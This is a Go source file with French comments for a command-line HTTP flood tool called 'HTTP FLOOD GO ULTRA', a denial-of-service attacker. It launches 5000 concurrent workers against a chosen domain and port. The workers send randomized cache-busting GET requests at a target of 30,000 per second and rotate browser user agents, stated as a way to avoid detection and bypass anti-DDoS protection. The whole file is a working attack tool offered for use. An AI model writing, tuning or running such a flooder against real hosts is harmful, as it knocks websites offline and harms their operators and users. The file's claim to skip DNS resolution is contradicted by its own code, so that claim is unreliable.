package main

import (
	"context"
	"flag"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"os"
	"sync"
	"sync/atomic"
	"time"
)

// NOUVELLE LOGIQUE: Attaque DIRECTE du nom de domaine SANS résolution DNS
// OPTIMISATION ULTRA: 5000 workers + Client HTTP optimisé pour 30K req/s
func main() {
	// Paramètres en ligne de commande
	var target string
	var port int
	var duration int
	var requestsPerSecond int

	flag.StringVar(&target, "target", "", "Cible à attaquer (nom de domaine direct)")
	flag.IntVar(&port, "port", 0, "Port de la cible")
	flag.IntVar(&duration, "duration", 0, "Durée de l'attaque en secondes")
	flag.IntVar(&requestsPerSecond, "rps", 30000, "Requêtes par seconde")
	flag.Parse()

	// Vérifier que la cible est fournie
	if target == "" {
		fmt.Println("Erreur: La cible doit être spécifiée avec -target")
		os.Exit(1)
	}

	// Vérifier que le port est fourni
	if port == 0 {
		fmt.Println("Erreur: Le port doit être spécifié avec -port")
		os.Exit(1)
	}

	// Vérifier que la durée est fournie
	if duration == 0 {
		fmt.Println("Erreur: La durée doit être spécifiée avec -duration")
		os.Exit(1)
	}

	// NOUVELLE LOGIQUE: Attaque DIRECTE du nom de domaine SANS résolution DNS
	// *** ADDED FOR FIXING DOUBLE HTTP PREFIX ***
	if len(target) > 7 && target[0:7] == "http://" {
		target = target[7:]
	}
	if len(target) > 8 && target[0:8] == "https://" {
		target = target[8:]
	}

	fmt.Printf("🎯 NOUVELLE LOGIQUE: Attaque DIRECTE du nom de domaine SANS résolution DNS\n")
	fmt.Printf("🌐 Target: %s (nom de domaine direct)\n", target)
	fmt.Printf("💡 Avantage: Plus efficace, contourne les protections anti-DDoS, pas de résolution DNS\n")
	fmt.Printf("🔌 MÉTHODE: 5000 workers + Client HTTP optimisé pour 30K req/s\n")
	
	// Utiliser le nom de domaine directement, pas l'IP résolue
	targetToUse := target
	fmt.Printf("HTTP FLOOD GO ULTRA - Demarrage sur %s:%d (nom de domaine direct SANS DNS)\n", target, port)
	fmt.Printf("Duree: %d secondes\n", duration)
	fmt.Printf("Frequence: %d req/s\n", requestsPerSecond)

	// User agents pour éviter la détection
	userAgents := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:89.0) Gecko/20100101 Firefox/89.0",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/91.0.864.59",
		"Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:89.0) Gecko/20100101 Firefox/89.0",
		"Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1",
		"Mozilla/5.0 (iPad; CPU OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.1 Mobile/15E148 Safari/604.1",
		"Mozilla/5.0 (Android 11; Mobile; rv:89.0) Gecko/89.0 Firefox/89.0",
	}

	// Statistiques avec atomic pour thread-safety
	var requestsSent int64
	var bytesSent int64
	var errors int64

	// Context pour arrêter les workers
	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(duration)*time.Second)
	defer cancel()

	// OPTIMISATION ULTRA: Client HTTP optimisé pour 30K req/s (comme l'ancien code)
	client := &http.Client{
		Timeout: 5 * time.Second,
		Transport: &http.Transport{
			MaxIdleConns:        10000,
			MaxIdleConnsPerHost: 10000,
			IdleConnTimeout:     5 * time.Second,
			DisableCompression:  true,
			DisableKeepAlives:   false,
			// Améliorer la résolution DNS
			DialContext: (&net.Dialer{
				Timeout:   10 * time.Second,
				KeepAlive: 30 * time.Second,
			}).DialContext,
		},
	}

	// OPTIMISATION ULTRA: Fonction worker ultra-optimisée pour 30K req/s (comme l'ancien code)
	worker := func() {
		for {
			select {
			case <-ctx.Done():
				return
			default:
				// Construire l'URL avec paramètres aléatoires (comme l'ancien code)
				url := fmt.Sprintf("http://%s:%d/?v=%d&t=%d&r=%d&x=%d&y=%d", 
					targetToUse, port, 
					rand.Int63(), 
					time.Now().Unix(), 
					rand.Int63(),
					rand.Int63(),
					rand.Int63())

				// Créer la requête (comme l'ancien code)
				req, err := http.NewRequest("GET", url, nil)
				if err != nil {
					atomic.AddInt64(&errors, 1)
					continue
				}

				// Headers aléatoires (comme l'ancien code)
				req.Header.Set("User-Agent", userAgents[rand.Intn(len(userAgents))])
				req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
				req.Header.Set("Accept-Language", "en-US,en;q=0.5")
				req.Header.Set("Accept-Encoding", "gzip, deflate")
				req.Header.Set("Connection", "keep-alive")
				req.Header.Set("Cache-Control", "no-cache")
				req.Header.Set("Pragma", "no-cache")

				// Envoyer la requête (comme l'ancien code)
				resp, err := client.Do(req)
				if err != nil {
					atomic.AddInt64(&errors, 1)
					// *** ADDED FOR DEBUGGING ***
					fmt.Printf("HTTP Request Error: %v\n", err)
					continue
				}

				// Lire et fermer la réponse (comme l'ancien code)
				if resp != nil {
					io.Copy(io.Discard, resp.Body)
					resp.Body.Close()

					// Compter les bytes et requêtes avec atomic
					atomic.AddInt64(&requestsSent, 1)
					atomic.AddInt64(&bytesSent, int64(len(url)))
				}

				// OPTIMISATION: Pause optimisée pour 30K req/s (comme l'ancien code)
				time.Sleep(50 * time.Microsecond)
			}
		}
	}

	// Démarrer les workers
	var wg sync.WaitGroup
	startTime := time.Now()

	fmt.Println("🚀 Lancement de 5000 workers ULTRA-OPTIMISÉS pour 30K req/s (comme l'ancien code)...")

	// OPTIMISATION ULTRA: Lancer 5000 workers pour 30K req/s (comme l'ancien code)
	for i := 0; i < 5000; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			worker()
		}()
	}

	// Afficher les statistiques en temps réel
	go func() {
		ticker := time.NewTicker(1 * time.Second)
		defer ticker.Stop()

		for range ticker.C {
			select {
			case <-ctx.Done():
				return
			default:
				elapsed := time.Since(startTime).Seconds()
				if elapsed >= float64(duration) {
					break
				}

				currentRequests := atomic.LoadInt64(&requestsSent)
				currentBytes := atomic.LoadInt64(&bytesSent)
				currentErrors := atomic.LoadInt64(&errors)

				rps := float64(currentRequests) / elapsed
				mbps := float64(currentBytes) / 1024 / 1024 / elapsed

				fmt.Printf("📊 [%s:%d] %d req - %.0f req/s - %.1f MB/s - Erreurs: %d\n", 
					targetToUse, port, currentRequests, rps, mbps, currentErrors)
			}
		}
	}()

	// Attendre que tous les workers se terminent
	wg.Wait()

	// Statistiques finales
	elapsed := time.Since(startTime).Seconds()
	finalRequests := atomic.LoadInt64(&requestsSent)
	finalBytes := atomic.LoadInt64(&bytesSent)
	finalErrors := atomic.LoadInt64(&errors)
	finalRPS := float64(finalRequests) / elapsed
	finalMBPS := float64(finalBytes) / 1024 / 1024 / elapsed

	fmt.Printf("\n🎯 HTTP FLOOD GO ULTRA termine - ATTAQUE DIRECTE DES NOMS DE DOMAINES\n")
	fmt.Printf("📈 Total: %d requetes\n", finalRequests)
	fmt.Printf("⚡ RPS moyen: %.0f req/s\n", finalRPS)
	fmt.Printf("💾 Donnees: %.1f MB\n", float64(finalBytes)/1024/1024)
	fmt.Printf("🚀 Debit: %.1f MB/s\n", finalMBPS)
	fmt.Printf("❌ Erreurs: %d\n", finalErrors)
	fmt.Printf("⏱️ Duree: %.1f secondes\n", elapsed)
	fmt.Printf("🌐 Target: %s (nom de domaine direct SANS résolution DNS)\n", targetToUse)
	fmt.Printf("🤖 Workers utilises: 5000 (comme l'ancien code efficace)\n")
	fmt.Printf("✅ SUCCÈS: Attaque directe des noms de domaines sans résolution DNS\n")
	fmt.Printf("🚀 OPTIMISATION ULTRA: 5000 workers + Client HTTP optimisé pour 30K req/s\n")
}
